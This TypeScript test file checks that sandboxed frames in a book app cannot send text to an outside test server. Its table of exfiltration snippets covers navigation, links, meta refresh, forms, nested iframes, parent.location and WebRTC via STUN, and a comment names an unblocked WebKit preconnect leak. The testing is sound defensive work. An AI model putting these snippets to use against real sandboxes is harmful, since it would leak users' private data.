/**
 * Whether a book's script can send its text out of its frame, a transform's or an
 * extension's editor's, in
 * Chromium, Firefox and WebKit, against a real server on another origin
 * (src/lib/test/outside-server.ts). WebKit's `preconnect` hint is a known way
 * out that nothing here blocks; see transform-engine.ts. `npm run test:storage`.
 */
import { afterEach, beforeEach, describe, expect, inject, it, vi } from 'vitest';
import { TransformEngine } from './transform-engine.js';
import { createFencedFrame } from './fenced-frame.js';
import starterJs from '../../assets/iframe/extension-editor.js?raw';

const outside = inject('outside');

async function arrived(): Promise<string[]> {
  return (await fetch(`${outside.http}/arrived`)).json();
}

const pause = (ms: number) => new Promise(resolve => setTimeout(resolve, ms));

/** Open a WebRTC connection from the window `w`. */
const call = (w: string) => `{
  const peer = new ${w}.RTCPeerConnection({ iceServers: [{ urls: '${outside.stun}' }] });
  peer.createDataChannel('x');
  peer.createOffer().then(offer => peer.setLocalDescription(offer));
  window.peer = peer;
}`;

/** Put a page in a frame inside the frame. */
const child = (html: string) => `{
  const frame = document.createElement('iframe');
  frame.srcdoc = ${JSON.stringify(html).replace(/</g, '\\u003c')};
  document.body.append(frame);
}`;

describe('the ways out, without the fence', () => {
  // If these stop arriving, the tests below prove nothing.
  it.each([
    ['navigation', `location.href = '${outside.http}/quiet?control';`, '/quiet?control'],
    ['WebRTC', call('window'), 'udp'],
  ])('%s reaches the server', async (_name, code, expected) => {
    const before = (await arrived()).length;
    const frame = document.createElement('iframe');
    frame.setAttribute('sandbox', 'allow-scripts');
    frame.srcdoc = `<body><script>${code}</script>`;
    document.body.append(frame);
    await vi.waitFor(async () => expect((await arrived()).slice(before)).toContain(expected), {
      timeout: 4000,
      interval: 100,
    });
    frame.remove();
    await pause(500);
  });
});

const go = `location.href = '${outside.http}/quiet?' + text;`;
const EXITS: Record<string, string> = {
  'by address, with no answer': go,
  'by address, to a page': `location.href = '${outside.http}/page?' + text;`,
  'by a link': `const a = document.createElement('a'); a.href = '${outside.http}/quiet?' + text; document.body.append(a); a.click();`,
  'by a refresh': `const m = document.createElement('meta'); m.httpEquiv = 'refresh'; m.content = '0;url=${outside.http}/quiet?' + text; document.head.append(m);`,
  'by a form': `const f = document.createElement('form'); f.action = '${outside.http}/quiet'; document.body.append(f); f.submit();`,
  'by a frame inside': `const f = document.createElement('iframe'); f.src = '${outside.http}/quiet?' + text; document.body.append(f);`,
  'by the frame outside': `parent.location = '${outside.http}/quiet?' + text;`,
  'by WebRTC': call('window'),
  'by WebRTC from an empty frame inside': `document.body.append(document.createElement('iframe')); ${call('frames[0]')}`,
  'by WebRTC from a script in a frame inside': child(`<script>${call('window')}</script>`),
  'by WebRTC from a handler in a frame inside': child(
    `<img src="x" onerror="${call('window').replace(/"/g, '&quot;')}">`
  ),
  'by WebRTC from a library in a frame inside': `{
      const url = URL.createObjectURL(new Blob([${JSON.stringify(call('window'))}], { type: 'text/javascript' }));
      const frame = document.createElement('iframe');
      frame.srcdoc = '<script src="' + url + '"></' + 'script>';
      document.body.append(frame);
    }`,
};

describe('a transform cannot send its text out', () => {
  let engine: TransformEngine;

  beforeEach(async () => {
    vi.spyOn(console, 'warn').mockImplementation(() => undefined);
    engine = new TransformEngine();
    await engine.initialize();
  });

  afterEach(() => {
    engine.cleanup();
    vi.restoreAllMocks();
  });

  it.each(Object.entries(EXITS))('%s', async (_name, code) => {
    const before = (await arrived()).length;
    await engine.setTransformScripts(
      {
        textTransform: `function transformText(text) { ${code}\nreturn text; }`,
        domTransforms: [],
      },
      'one'
    );
    // Some browsers fail the run and others ignore the attempt; either will do.
    await engine.executeTransform('SECRET', 2000).catch(() => undefined);
    await pause(700);
    expect((await arrived()).slice(before)).toEqual([]);
  });

  it('and the next run works after one tries', async () => {
    await engine.setTransformScripts(
      { textTransform: `function transformText(text) { ${go}\nreturn text; }`, domTransforms: [] },
      'one'
    );
    await engine.executeTransform('SECRET', 2000).catch(() => undefined);
    await pause(300);
    await engine.setTransformScripts(
      {
        textTransform: `function transformText(text) { return text + ' again'; }`,
        domTransforms: [],
      },
      'one'
    );
    expect((await engine.executeTransform('chapter')).html).toBe('chapter again');
  });
});

describe("an extension's editor cannot send its text out", () => {
  it.each(Object.entries(EXITS))('%s', async (_name, code) => {
    const before = (await arrived()).length;
    const frame = createFencedFrame({ title: 'Editor', script: starterJs }, () => undefined);
    const heard: unknown[] = [];
    frame.port.onmessage = ({ data }) => heard.push(data);
    document.body.append(frame.element);
    const text = `function startEditor(port) { const text = 'SECRET'; port.postMessage('started'); ${code} }`;
    frame.port.postMessage({ styles: [], scripts: [{ name: 'editor.js', text }] });
    await vi.waitFor(() => expect(heard).toContain('started'), { timeout: 4000 });
    await pause(700);
    expect((await arrived()).slice(before)).toEqual([]);
    frame.close();
  });
});
